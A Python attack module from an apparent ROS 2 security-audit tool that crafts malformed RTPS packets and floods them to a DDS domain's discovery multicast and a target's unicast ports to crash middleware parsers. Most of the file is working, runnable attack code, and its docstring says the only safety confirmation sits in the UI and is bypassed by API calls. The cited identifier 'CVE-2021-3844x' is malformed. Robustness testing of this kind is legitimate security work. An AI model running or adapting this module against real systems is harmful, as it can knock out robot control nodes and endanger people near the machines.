"""
ros2_rtps_fuzz: sends malformed RTPS submessages to the DDS domain to test
middleware parser robustness (failure class CVE-2021-3844x / rmw_fastrtps #828).

PHYSICAL RISK N3 — this module is NOT passive: a vulnerable DDS parser may
**crash or execute code** on receipt of these packets, stopping critical nodes on the
robot. Intended ONLY for labs / explicitly authorized systems; never
against a physical robot in production.

Scope warning: N≥2 risk confirmation lives in the frontend (AuditLauncher),
so it ONLY protects manual launches. A playbook or direct API call
can run this module without that confirmation — treat it as a dangerous capability
and restrict its use through process/authorization, not the UI.

How: build RTPS packets with a valid header (magic+version+vendor+guid) and a
deliberately corrupted DATA submessage — length `octetsToNextHeader` greater than the
buffer (over-read), ParameterList with a PID whose declared length overflows, and
serializedPayload with an absurdly long CDR string — and send them to the ports of
domain discovery (multicast SPDP 239.255.0.1 + target metatraffic unicast).

The target process is not observed: the module confirms traffic was sent, not
crash. This is a robustness/DoS probe, not a measured-impact test.
"""
from __future__ import annotations

import os
import socket
import struct
import time

from rosario_contracts import AttackModule, AuditReportSchema, Finding, Severity, TargetParams

_RTPS_MAGIC = b"RTPS"
_SPDP_MULTICAST = "239.255.0.1"


def _rtps_header() -> bytes:
    """Valid RTPS header: magic + ProtocolVersion 2.3 + VendorId + guidPrefix(12)."""
    return _RTPS_MAGIC + bytes([2, 3]) + b"\x01\x0f" + os.urandom(12)


def _sm(sm_id: int, flags: int, body: bytes, *, octets_override: int | None = None) -> bytes:
    """RTPS submessage: [id][flags][octetsToNextHeader LE][body]."""
    n = octets_override if octets_override is not None else len(body)
    return bytes([sm_id, flags]) + struct.pack("<H", n & 0xFFFF) + body


def _malformed_packets() -> list[bytes]:
    """Set of malformed RTPS packets (each targets a parser assumption)."""
    pkts: list[bytes] = []
    hdr = _rtps_header

    # 1) DATA with octetsToNextHeader = 0xFFFF but a short body → length over-read.
    pkts.append(hdr() + _sm(0x15, 0x05, b"\x00\x00\x10\x00" + os.urandom(12), octets_override=0xFFFF))

    # 2) DATA with a ParameterList whose PID declares length 0xFFFF but has no data
    #    (QoS parser class, e.g. PID_BUILTIN_ENDPOINT_QOS).
    #    body: extraFlags(2)+octetsToInlineQos(2=16)+readerId(4)+writerId(4)+seq(8)
    #    +CDR scheme(PL_CDR_LE 0x0003,0x0000)+ParameterList[pid=0x0032,len=0xFFFF]
    plist = struct.pack("<HH", 0x0032, 0xFFFF)
    body2 = struct.pack("<H", 0) + struct.pack("<H", 16) + (b"\x00" * 4) + (b"\xc2\x00\x01\x00") \
        + struct.pack("<Q", 1) + b"\x03\x00\x00\x00" + plist
    pkts.append(hdr() + _sm(0x15, 0x07, body2))  # flags: E+Q+D

    # 3) DATA with serializedPayload = CDR string of length 0xFFFFFFFF (no data).
    body3 = struct.pack("<H", 0) + struct.pack("<H", 16) + (b"\x00" * 4) + (b"\xc2\x00\x01\x00") \
        + struct.pack("<Q", 1) + b"\x01\x00\x00\x00" + struct.pack("<I", 0xFFFFFFFF)
    pkts.append(hdr() + _sm(0x15, 0x05, body3))

    # 4) Submessage with an unknown id, inconsistent length, and noise.
    pkts.append(hdr() + _sm(0x7F, 0x01, os.urandom(24), octets_override=4))

    # 5) RTPS magic + random padding (pure state-machine fuzzing).
    pkts.append(hdr() + os.urandom(64))
    return pkts


class ROS2RtpsFuzzModule(AttackModule):
    MODULE_NAME = "ros2_rtps_fuzz"
    ROS_VERSION = "2"
    PHASE = "exploit"
    DEFAULT_DURATION = 8
    DESCRIPTION = (
        "N3 (lab only): sends malformed RTPS packets to the DDS domain to test middleware "
        "parser robustness (CVE-2021-3844x / rmw_fastrtps #828 failure class). A vulnerable parser "
        "may crash or execute code. This confirms packet delivery only, not a crash."
    )
    REQUIRED_PARAMS: list[str] = []
    OPTIONAL_PARAMS = ["duration_seconds"]

    def validate_params(self, params: TargetParams) -> None:
        pass

    def run(self, params: TargetParams) -> AuditReportSchema:
        domain = int(params.ros_domain_id) if params.ros_domain_id is not None else 0
        duration = max(1, min(int(params.duration_seconds or self.DEFAULT_DURATION), 60))

        # Domain discovery ports (RTPS port mapping: PB=7400, DG=250, d0/d1).
        base = 7400 + 250 * domain
        mc_port = base + 0           # metatraffic multicast (SPDP)
        uni_ports = [base + 10 + 2 * pid for pid in range(4)]  # metatraffic unicast (participants 0-3)

        self.log.warning(
            f"[N3] RTPS fuzz against domain {domain} ({params.target_ip}) — "
            f"multicast {_SPDP_MULTICAST}:{mc_port}, unicast {uni_ports}. Authorized environments only."
        )

        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        sock.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 2)

        templates = _malformed_packets()
        sent = 0
        errors = 0
        end = time.time() + duration
        i = 0
        try:
            while time.time() < end:
                pkt = templates[i % len(templates)]
                # fresh header per send (random guidPrefix) to avoid de-duplication.
                pkt = _rtps_header() + pkt[20:]
                try:
                    sock.sendto(pkt, (_SPDP_MULTICAST, mc_port))
                    sent += 1
                    for p in uni_ports:
                        sock.sendto(pkt, (params.target_ip, p))
                        sent += 1
                except OSError:
                    errors += 1
                i += 1
                if i % 20 == 0:
                    self.log.progress(min(1.0, (duration - (end - time.time())) / duration),
                                      f"RTPS fuzzing · {sent} packets")
                time.sleep(0.05)
        finally:
            sock.close()

        self.log.success(f"RTPS fuzz complete: sent {sent} malformed packets ({errors} socket errors)")

        finding = Finding(
            title="Malformed RTPS fuzz packets sent to the DDS domain",
            description=(
                f"Sent {sent} deliberately malformed RTPS packets (inconsistent lengths, "
                f"ParameterList and CDR strings with absurd lengths) to discovery on domain {domain} "
                f"(multicast {_SPDP_MULTICAST}:{mc_port} + target unicast). This is the input class "
                f"that crashed DDS parsers in CISA ICSA-21-315-02 (CVE-2021-3844x) and rmw_fastrtps #828. "
                f"A vulnerable middleware may crash or execute code; a crash of the target process "
                f"cannot be observed here — verify robot availability after the test."
            ),
            evidence=f"domain={domain} · packets={sent} · templates={len(templates)} · "
                     f"mc={_SPDP_MULTICAST}:{mc_port} · unicast={uni_ports}",
            severity=Severity.HIGH,
            confidence="potential",
        )
        return AuditReportSchema(
            session_id=params.audit_session_id,
            module_name=self.MODULE_NAME,
            severity=Severity.HIGH,
            summary=f"RTPS fuzz: {sent} malformed packets sent to domain {domain}",
            findings=[finding],
            success=True,
        )
